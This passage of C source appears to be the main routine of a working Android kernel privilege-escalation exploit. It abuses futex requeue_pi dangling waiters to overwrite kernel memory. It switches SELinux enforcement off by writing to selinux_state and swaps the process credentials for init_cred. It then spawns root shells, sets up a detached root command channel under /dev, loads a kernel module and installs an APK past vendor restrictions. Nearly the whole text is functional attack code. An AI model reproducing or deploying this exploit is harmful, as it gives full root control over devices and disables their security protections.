         * 2000 even when the swap landed - geteuid() is the real signal.
         * Afterwards fork(): copy_creds() prepares a fresh cred object from
         * current->cred for a non-thread child, so the child has
         * cred == real_cred with uid 0 and can commit_creds/setresuid/exec
         * without tripping BUG_ON(cred != real_cred). */
        {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                mark("r1-start");
                if (run_stage(g_text + OFF_INIT_STACK, g_text + OFF_SELINUX_STATE)) {
                    mark("r1-failed"); return 3;
                }
                mark("r1-done");
                if (selinux_enforcing() == 0) {
                    ok = 1;
                    mark("r1-verified");
                } else {
                    mark("r1-noeffect-retry");
                }
            }
            if (!ok) { mark("r1-give-up"); return 3; }
        }
        {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                if (run_stage(g_text + OFF_INIT_CRED, g_cur + TASK_CRED)) {
                    mark("r2-failed"); return 3;
                }
                mark("r2-done");
                if (geteuid() == 0) { ok = 1; mark("r2-verified"); }
                else mark("r2-noeffect-retry");
            }
            show_ids("after-r2(geteuid must be 0)");
            if (!ok) { mark("r2-give-up"); return 4; }
        }
        if (g_probe == 31) {
            int attempt, ok = 0;
            for (attempt = 0; attempt < 3 && !ok; attempt++) {
                if (run_stage(g_text + OFF_INIT_CRED, g_cur + (TASK_CRED - 8))) {
                    mark("r3-failed"); return 3;
                }
                mark("r3-done");
                if (getuid() == 0) { ok = 1; mark("r3-verified"); }
                else mark("r3-noeffect-retry");
            }
            if (!ok) { mark("r3-give-up"); return 3; }
            show_ids("after-r3");
        }
        {
            long pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                if (g_probe == 51 || g_probe == 52) {
                    char params[96] = "";
                    char b[96];
                    long ir, sp;
                    int ie, st = 0;

                    /* Previous boot's ramoops records first: a panic inside
                     * init_module() reboots before anything can be read back. */
                    dump_pstore("/data/local/tmp/pstore");
                    /* MIUI blocks adb install for the shell uid but not for
                     * uid 0; a throwaway child keeps the install off this
                     * process while the module comes up below. */
                    if (g_probe == 52 && g_apk_path) {
                        sp = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp == 0) {
                            execl("/system/bin/pm", "pm", "install", "-r", g_apk_path, (char *)NULL);
                            _exit(127);
                        }
                        if (sp > 0) {
                            syscall(__NR_wait4, sp, &st, 0, 0);
                            printf("[apk] pm install -r %s -> st=%d\n", g_apk_path, st);
                            fflush(stdout);
                            ms(2000);   /* let PackageManagerService flush packages.list */
                        }
                    }
                    if (g_probe == 52)
                        snprintf(params, sizeof(params), "kln=0x%llx level=3",
                                 (unsigned long long)(g_text + OFF_KALLSYMS_LOOKUP_NAME));
                    /* only readable while the sysctl is off; see klog_save() */
                    dmesg_unrestrict();
                    ir = syscall(__NR_init_module, g_ko_buf, (unsigned long)g_ko_len, params);
                    ie = errno;
                    snprintf(b, sizeof(b), "insmod ret=%ld eno=%d", ir, ir ? ie : 0);
                    mark(b);
                    printf("[insmod] init_module = %ld (%s)\n", ir, ir ? strerror(ie) : "ok");
                    fflush(stdout);
                    klog_save("/data/local/tmp/kmsg-insmod.txt", "insmod");
                    if (ir != 0) {
                        mark(g_probe == 52 ? "sukisu-load-failed" : "insmod-failed");
                        _exit(5);
                    }
                    if (g_probe == 52 && g_sukisu_script) {
                        /* This child inherited init_cred, whose SID is the kernel
                         * domain, and system services (pm/am/cmd) are not
                         * reachable from there.  r1 left SELinux permissive, so
                         * the module's own domain can simply be entered; it
                         * exists because init_module() loaded the policy above.
                         *
                         * The script is forked rather than exec'd: init_module()
                         * restored enforcing, so this process (kernel domain) can
                         * no longer open /data/local/tmp/p3x.log, and the
                         * completion mark has to be written after the script by
                         * the one process that is still in the module's
                         * permissive domain.  An exec would replace it. */
                        int cf, w, st2 = 0;
                        long sp2;

                        cf = open("/proc/self/attr/current", O_WRONLY);
                        if (cf >= 0) {
                            w = write(cf, "u:r:ksu:s0", 11);
                            snprintf(b, sizeof(b), "ctx-ksu-%s", w == 11 ? "ok" : "ep");
                            mark(b);
                            close(cf);
                        } else {
                            mark("ctx-ksu-open-ep");
                        }
                        fflush(stdout);
                        sp2 = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
                        if (sp2 == 0) {
                            execl("/system/bin/sh", "sh", g_sukisu_script, (char *)NULL);
                            _exit(127);
                        }
                        if (sp2 > 0) syscall(__NR_wait4, sp2, &st2, 0, 0);
                        snprintf(b, sizeof(b), "sukisu-script st=%d", st2);
                        mark(b);
                        mark((st2 & 0xff) == 0 ? "sukisu-done" : "sukisu-failed");
                        fflush(stdout);
                        _exit((st2 & 0xff) == 0 ? 0 : 5);
                    }
                    _exit(0);
                }
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                char *av28[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof", NULL };
                char *av30[] = { "sh", "-c",
                    "echo $$ > /dev/p3x_rootd.pid; chmod 666 /dev/p3x_rootd.pid; "
                    ": > /dev/p3x_cmd.sh; chmod 666 /dev/p3x_cmd.sh; "
                    ": > /dev/p3x_out; chmod 666 /dev/p3x_out; "
                    "while :; do "
                    "if [ -s /dev/p3x_cmd.sh ]; then "
                    "cp /dev/p3x_cmd.sh /dev/p3x_cmd.run; "
                    ": > /dev/p3x_cmd.sh; "
                    "sh /dev/p3x_cmd.run > /dev/p3x_out 2>&1; "
                    "chmod 666 /dev/p3x_out; rm -f /dev/p3x_cmd.run; fi; "
                    "sleep 1; done", NULL };
                char *av29[] = { "sh", "-c",
                    "id; echo context=$(cat /proc/self/attr/current); "
                    "grep -E '^(Uid|Gid|CapEff)' /proc/self/status; getenforce; "
                    "touch /data/local/tmp/rootproof && chown 0:0 /data/local/tmp/rootproof && "
                    "ls -l /data/local/tmp/rootproof; "
                    "echo '=== root shell ==='; exec /system/bin/sh", NULL };
                /* no setresgid: cred is already init_cred; commit_creds would BUG */
                if (g_probe == 30) {
                    /* detached root command channel: drop a script at
                     * /data/local/tmp/rootcmd.sh, read the root output from
                     * /data/local/tmp/rootout.  Nowhere near the dangling
                     * pi waiters, so it outlives this exploit process. */
                    setsid();
                    if (syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0) == 0) {
                        execve("/system/bin/sh", av30, ep);
                        _exit(1);
                    }
                    _exit(0);
                }
                if (g_probe == 40) {
                    int fr = do_frp_test();
                    fflush(stdout);
                    _exit(fr ? 2 : 0);
                }
                if (g_probe == 41) {
                    const char *cmd = (argc > 2) ? argv[2] : "id";
                    size_t cl = strlen(cmd) + 160;
                    char *cb = malloc(cl);
                    char *av41[4];
                    av41[0] = "sh"; av41[1] = "-c"; av41[2] = cb; av41[3] = NULL;
                    if (cb) snprintf(cb, cl, "%s > /dev/p3x_rootout 2>&1; chmod 666 /dev/p3x_rootout", cmd);
                    execve("/system/bin/sh", av41, ep);
                    _exit(127);
                }
                /* no setresuid: already uid 0 via init_cred */
                show_ids("child");
                mark("child-exec");
                fflush(stdout);
                execve("/system/bin/sh", g_probe == 29 ? av29 : av28, ep);
                printf("[!] execve failed: %s\n", strerror(errno));
                _exit(127);
            } else {
                char b[64];
                int st = 0;
                snprintf(b, sizeof(b), "fork-pid=%ld", pid);
                mark(b);
                syscall(__NR_wait4, pid, &st, 0, 0);
                mark("wait4-done");
                printf("[+] root child exited st=%d\n", st);
                fflush(stdout);
                if (g_probe == 51 || g_probe == 52) {
                    /* Best effort only.  init_module() restored enforcing and
                     * this process is in the kernel domain, so /data/local/tmp
                     * is closed to it (avc: denied { search } shell_data_file).
                     * Switching domain would not help: /proc/<pid> was created
                     * while this process was still u:r:shell:s0, and it is that
                     * cached inode label the kernel domain cannot search.  In
                     * mode 52 the child - which is in the module's permissive
                     * domain - writes the completion mark after the script; for
                     * mode 51 run.ps1 reads /proc/modules instead. */
                    mark((st & 0xff) == 0 ? (g_probe == 52 ? "sukisu-done" : "insmod-done")
                                          : (g_probe == 52 ? "sukisu-failed" : "insmod-failed"));
                }
            }
        }
        /* Leave the way mode 28 did: exit normally.  Keeping the process alive
         * with three stage-W threads that still carry dangling pi_blocked_on
         * pointers was what preceded the last two spontaneous reboots.
         * stdout goes to gl12.out, and _exit() does not flush it. */
        fflush(stdout);
        mark("main-exit");
        _exit(0);
    }

    /* W comes up first and only reports its stack; the stage threads must not
     * start before the forged lock address is known, or they race ahead. */
    {
        static struct fset fs;
        g_fs = &fs;
        fs.L = fs.L2 = fs.M1 = fs.M2 = fs.Bf = 0;
    }
    pthread_create(&thW, NULL, w_thr, NULL);

    /* The forged rt_mutex has to live in memory that is certainly zero: an
     * empty waiter tree, owner == NULL and an unlocked wait_lock.  W's own vmap
     * stack gives us such a page once W has told us where its stack is. */
    for (i = 0; i < 3000 && !g_stack_base; i++) ms(1);
    if (g_stack_base) {
        g_fake_lock = g_stack_base + 0x100;
        g_zero_val  = g_stack_base + 0x200;
        g_zero_tgt  = g_stack_base + 0x208;
        printf("[+] fake lock page: 0x%llx (W stack base 0x%llx)\n",
               (unsigned long long)g_fake_lock, (unsigned long long)g_stack_base);
    } else {
        printf("[!] no stack leak, falling back to init_stack page\n");
    }
    {
        uint64_t zlock = g_fake_lock ? g_fake_lock : (g_text + OFF_INIT_STACK + 0x1000);
        uint64_t zval  = g_zero_val  ? g_zero_val  : (g_text + OFF_INIT_STACK + 0x2000);
        uint64_t ztgt  = g_zero_tgt  ? g_zero_tgt  : (g_text + OFF_INIT_STACK + 0x2008);

        g_lock = zlock;                       /* always a dead zero page */
        switch (g_probe) {
        case 1:  g_pc = 0;                    g_right = g_text + OFF_SELINUX_STATE; break;
        case 2:  g_pc = g_text + OFF_INIT_CRED; g_right = ztgt;                   break;
        case 3:  g_pc = zval;                 g_right = g_cur + TASK_CRED;          break;
        case 4:  g_pc = g_text + OFF_INIT_CRED; g_right = g_task + TASK_CRED;         break;
        case 8:  g_pc = g_cur + TASK_CRED - 0x10; g_right = ztgt;                   break;
        case 9:  g_pc = 0;                    g_right = g_text + OFF_PERF_PARANOID; break;
        case 10: g_pc = g_text + OFF_RND_VA_SPACE - 8; g_right = ztgt;                 break;
        case 11: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_cur + TASK_CRED;    break;
        case 12: g_pc = g_text + OFF_RND_VA_SPACE;     g_right = g_text + OFF_PERF_PARANOID; break;
        /* observed erase: stamp a parent so that the tie-break write lands on the
         * readable sysctl_perf_event_paranoid, keep the main write in a zero page */
        case 13: g_pc = g_text + OFF_PERF_PARANOID - 8; g_right = ztgt;               break;
        /* same page as cred but harmless field: tie-break write hits comm */
        case 16: g_pc = g_cur + TASK_CRED;             g_right = ztgt;               break;
        /* no-op cred write: the value written back is the credential the task
         * already has, so only the tie-break write (cred+8) changes anything */
        case 15: g_pc = g_my_cred;                     g_right = g_cur + TASK_CRED;  break;
        /* cred swap, but main stays in userspace afterwards: separates "the
         * new cred is broken" from "a syscall path is unhappy with it" */
        case 17: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* real_cred first: tells us whether the two cred pointers disagreeing
         * is what breaks, or the value itself */
        case 18: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + (TASK_CRED - 8);     break;
        case 19: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 22: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 23: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 24: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 25: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        case 26: g_pc = g_text + OFF_INIT_CRED;        g_right = g_cur + TASK_CRED;  break;
        /* disable SELinux: main write *(selinux_state) = init_stack, whose low
         * 16 bits are 0 so bytes 0 (initialized) and 1 (enforcing) become 0. */
        case 27: g_pc = g_text + OFF_INIT_STACK;       g_right = g_text + OFF_SELINUX_STATE; break;
        case 28: g_pc = g_text + OFF_INIT_CRED;         g_right = g_cur + TASK_CRED;        break;
        default: g_pc = g_text + OFF_INIT_CRED; g_right = g_cur + TASK_CRED;        break;
        }
    }
    printf("[+] pc=0x%llx target=0x%llx fake_lock=0x%llx task=0x%llx\n",
           (unsigned long long)g_pc, (unsigned long long)g_right,
           (unsigned long long)g_lock, (unsigned long long)g_task);
    printf("[+] stamp offsets: pc=0x%x right=0x%x left=0x%x task=0x%x lock=0x%x prio=0x%x\n",
           STAMP_OFF(W_PC), STAMP_OFF(W_RIGHT), STAMP_OFF(W_LEFT),
           STAMP_OFF(W_TASK), STAMP_OFF(W_LOCK), STAMP_OFF(W_PRIO));

    pthread_create(&thH, NULL, h_thr, NULL);
    pthread_create(&thT1, NULL, t1_thr, NULL);
    pthread_create(&thT2, NULL, t2_thr, NULL);

    pthread_create(&thHB, NULL, hb_thr, NULL);

    waitv(&g_h_locked);
    waitv(&g_w_owns_bf);
    waitv(&g_w_owns_m2);

    g_t2_go = 1;
    __sync_synchronize();
    waitv(&g_t2_owns_m1);
    ms(120);

    g_t1_go = 1;
    __sync_synchronize();
    ms(150);
    g_h_unlock = 1;
    __sync_synchronize();
    if (!waitms(&g_t1_owns_l, 3000)) { printf("[!] T1 did not take L\n"); return 1; }
    ms(150);
    waitv(&g_t1_blocked_m1);
    ms(250);
    printf("[+] stage1 ready: T1 owns L, T2 owns M1, W owns M2/Bf\n");

    mark("stage1-ready");

    g_w_queued = 1;
    __sync_synchronize();
    ms(250);
    printf("[dbg] L=%d(0x%x) M1=%d M2=%d Bf=%d tids T1=%d T2=%d W=%d\n",
           g_fs->L, (unsigned)g_fs->L, g_fs->M1, g_fs->M2, g_fs->Bf, g_tid_t1, g_tid_t2, g_tid_w);
    printf("[dbg] state T1=%c T2=%c W=%c  T1_done=%d T1_ret=%d  W_returned=%d W_ret=%d\n",
           state_of(g_tid_t1), state_of(g_tid_t2), state_of(g_tid_w),
           g_t1_done, g_t1_ret, g_w_returned, g_w_ret);
    r1 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#1 = %d (%s)%s\n", r1, r1 ? strerror(-r1) : "ok",
           r1 == -EDEADLK ? "  <<< dangling waiter" : "");
    if (r1 != -EDEADLK) { ms(300); return 1; }

    g_fs->L = 0;
    __sync_synchronize();
    ms(50);
    r2 = cmp_requeue_pi(&g_fs->L2, &g_fs->L);
    printf("[+] requeue#2 = %d (%s)\n", r2, r2 ? strerror(-r2) : "ok");
    if (!waitms(&g_w_returned, 3000)) { printf("[!] W did not return\n"); ms(1000); return 2; }
    printf("[+] W returned ret=%d, now spinning in userspace\n", g_w_ret);

    mark("stage2-requeue2");

    /* T2's timed wait must expire so that W has no pi waiters left */
    if (!waitms(&g_t2_done, T2_TIMEOUT_MS + 3000)) {
        printf("[!] T2 did not time out\n");
        return 2;
    }
    printf("[+] T2 left M2 wait, ret=%d (%s) -> W's pi_waiters empty\n",
           g_t2_ret, g_t2_ret ? strerror(-g_t2_ret) : "ok");

    mark("t2-gone");
    g_stamp_go = 1;
    __sync_synchronize();
    if (!waitms(&g_w_stamped, 3000)) { printf("[!] W did not stamp\n"); return 2; }
    printf("[+] W stamped waiter, setsockopt ret=%d\n", g_stamp_ret);
    mark("stamped");

    /* raise H_B's priority: allowed here, RLIMIT_NICE=40 */
    {
        int r = setpriority(PRIO_PROCESS, (id_t)g_tid_hb, -10);
        printf("[+] setpriority(H_B,-10) = %d errno=%d\n", r, errno);
    }

    mark("pre-trigger");
    if (g_probe == 22 || g_probe == 23 || g_probe == 24) {
        pthread_t thP;
        prog_open();
        pthread_create(&thP, NULL, prog_thr, NULL);
        ms(120);
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        pthread_t thLOG;
        pthread_create(&thLOG, NULL, logger_thr, NULL);
        /* say it before the trigger: from here on main makes no syscall at all */
        printf("[+] main spinning, logger thread reports\n");
    }
    g_hb_go = 1;
    __sync_synchronize();
    if (g_probe == 22 || g_probe == 23 || g_probe == 24 || g_probe == 25 || g_probe == 26) {
        /* the last value visible to the watcher is the last syscall that made it */
        mark("L0");
        {
            /* userspace-only delay so the trigger has certainly completed */
            unsigned long d; volatile unsigned long k = 0;
            for (d = 0; d < 40000000UL; d++) k += d;
        }
        mark("L1");
        if (g_prog) g_prog[0] = 'S';
        if (g_probe == 22) {
            syscall(__NR_getpid);
            if (g_prog) g_prog[0] = 'p';
            syscall(__NR_getuid);
            if (g_prog) g_prog[0] = 'u';
            syscall(__NR_gettid);
            if (g_prog) g_prog[0] = 't';
            syscall(__NR_nanosleep, &(struct timespec){0, 1000000}, NULL);
            if (g_prog) g_prog[0] = 'n';
            syscall(__NR_write, 1, "W", 1);
            if (g_prog) g_prog[0] = 'w';
            {
                int fd = syscall(__NR_openat, AT_FDCWD, "/proc/self/status", O_RDONLY, 0);
                if (g_prog) g_prog[0] = 'o';
                if ((long)fd >= 0) syscall(__NR_close, fd);
            }
            if (g_prog) g_prog[0] = 'c';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 26) {
            /* We are uid 0 with full caps but in the kernel domain, so file
             * writes are denied by SELinux.  If the kernel domain may still
             * write selinuxfs, this flips the whole system to permissive and
             * makes every later step possible. */
            int fd = syscall(__NR_openat, AT_FDCWD, "/sys/fs/selinux/enforce", O_WRONLY, 0);
            if (fd >= 0) {
                syscall(__NR_write, fd, "0", 1);
                syscall(__NR_close, fd);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 25) {
            /* commit_creds() has BUG_ON(task->cred != real_cred): fork() gives
             * the child a fresh cred that is both real_cred and cred, copied
             * from the swapped one, so the child may exec without tripping it. */
            long pid;
            mark("L2");
            write(1, "[25] pre-fork\n", 14);
            pid = syscall(__NR_clone, SIGCHLD, 0, 0, 0, 0);
            if (pid == 0) {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; grep -E 'Uid|Gid|CapEff' /proc/self/status",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                mark("C1");
                write(1, "[25] child alive\n", 17);
                {
                    long e = syscall(__NR_execve, "/system/bin/sh", av, ep);
                    char cb[48];
                    snprintf(cb, sizeof(cb), "C2 exec=%ld errno=%d", e, errno);
                    mark(cb);
                }
                write(1, "[25] exec failed\n", 18);
            } else {
                char b[64];
                int n;
                snprintf(b, sizeof(b), "L3 pid=%ld errno=%d", pid, errno);
                mark(b);
                n = snprintf(b, sizeof(b), "[25] fork pid=%ld\n", pid);
                write(1, b, n);
            }
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else if (g_probe == 24) {
            /* commit_creds() also fixes real_cred and the gid garbage */
            syscall(__NR_setresgid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'g';
            syscall(__NR_setresuid, 0, 0, 0);
            if (g_prog) g_prog[0] = 'U';
            {
                long r = syscall(__NR_setuid, 0);
                (void)r;
            }
            if (g_prog) g_prog[0] = 'V';
            {
                static char *const av[] = { "sh", "-c",
                    "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                    NULL };
                static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
                syscall(__NR_execve, "/system/bin/sh", av, ep);
            }
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        } else {
            static char *const av[] = { "sh", "-c",
                "id; echo ---; cat /proc/self/attr/current; echo ---; cat /proc/self/status | grep -E 'Uid|Gid'",
                NULL };
            static char *const ep[] = { "PATH=/sbin:/system/sbin:/system/bin:/system/xbin", NULL };
            syscall(__NR_execve, "/system/bin/sh", av, ep);
            if (g_prog) g_prog[0] = 'X';
            for (;;) { unsigned long i; volatile unsigned long k = 0;
                       for (i = 0; i < 1000000UL; i++) k += i; }
        }
    }
    if (g_probe == 8 || g_probe == 11 || g_probe == 17 || g_probe == 19) {
        volatile unsigned long sink = 0;
        for (;;) { unsigned long i; for (i = 0; i < 1000000UL; i++) sink += i; }
    }
    if (g_probe == 7) {
        /* no syscall at all after the write: isolates "the cred value is
         * broken" from "some syscall path is unhappy with it" */
        volatile unsigned long sink = 0;
        char b[96];
        unsigned long i;
        for (i = 0; i < 4000000UL; i++) sink += i;
        snprintf(b, sizeof(b), "spin done euid=%d sink=%lu",
                 (int)geteuid(), (unsigned long)sink);
        mark(b);
        printf("[+] %s\n", b);
    } else {
        /* fine-grained survival marks: a panic before the check leaves the
         * last tick here, which tells us whether main or H_B died. */
        char b[96];
        int i;
        for (i = 0; i < 16; i++) {
            ms(10);
            if (g_probe == 0) { snprintf(b, sizeof(b), "t+%dms", (i + 1) * 10); mark(b); }
        }
    }
    if (!waitms(&g_hb_started, 1000)) printf("[!] H_B not started\n");
    {
        /* record the outcome before anything else can go wrong */
        char b[128];
        snprintf(b, sizeof(b), "post-trigger uid=%d euid=%d gid=%d hb_ret=%d hb_done=%d",
                 (int)getuid(), (int)geteuid(), (int)getgid(), g_hb_ret, g_hb_done);
        mark(b);
        printf("[+] %s\n", b);
    }

    if (g_probe == 1 || g_probe == 9 || g_probe == 10 || g_probe == 12 || g_probe == 13) {
        char b[64];
        char m[160];
        int fd;
        ssize_t rn = -1;
        if (g_probe == 1) {
            fd = open("/sys/fs/selinux/enforce", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[probe] selinux enforce = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "probe-enforce=%s", rn > 0 ? b : "?\n");
        } else if (g_probe == 10) {
            fd = open("/proc/sys/kernel/randomize_va_space", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[collat] randomize_va_space = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "collat-rndva=%s", rn > 0 ? b : "?\n");
        } else {
            fd = open("/proc/sys/kernel/perf_event_paranoid", O_RDONLY);
            if (fd >= 0) {
                rn = read(fd, b, sizeof(b) - 1);
                if (rn > 0) { b[rn] = 0; printf("[zero] perf_event_paranoid = %s", b); }
                close(fd);
            }
            snprintf(m, sizeof(m), "zero-paranoid=%s", rn > 0 ? b : "?\n");
        }
        mark(m);
        ms(200);
        return 0;
    }

    mark("after-write");
    {
        /* probe modes do not touch cred: show the process name so that a
         * collateral write into task_struct+0x7f0 (comm) is visible */
        char nm[17];
        memset(nm, 0, sizeof(nm));
        if (syscall(__NR_prctl, 15 /*PR_GET_NAME*/, nm) == 0) {
            char hx[64];
            int k;
            char *o = hx;
            for (k = 0; k < 8; k++) o += sprintf(o, "%02x", (unsigned char)nm[k]);
            *o = 0;
            printf("[+] comm=%s hex=%s\n", nm, hx);
        }
    }
    show_ids("after write");
    if (geteuid() == 0 || getuid() == 0) {
        printf("[+] cred write landed, we are root\n");
        if (setresgid(0, 0, 0) < 0) printf("[!] setresgid: %s\n", strerror(errno));
        if (setresuid(0, 0, 0) < 0) printf("[!] setresuid: %s\n", strerror(errno));
        show_ids("after setresuid");
        fflush(stdout);
        execl("/system/bin/sh", "sh", (char *)0);
        perror("execl sh");
        return 0;
    }
    printf("[-] no root, cred was not replaced\n");
    ms(200);
    return 3;
}
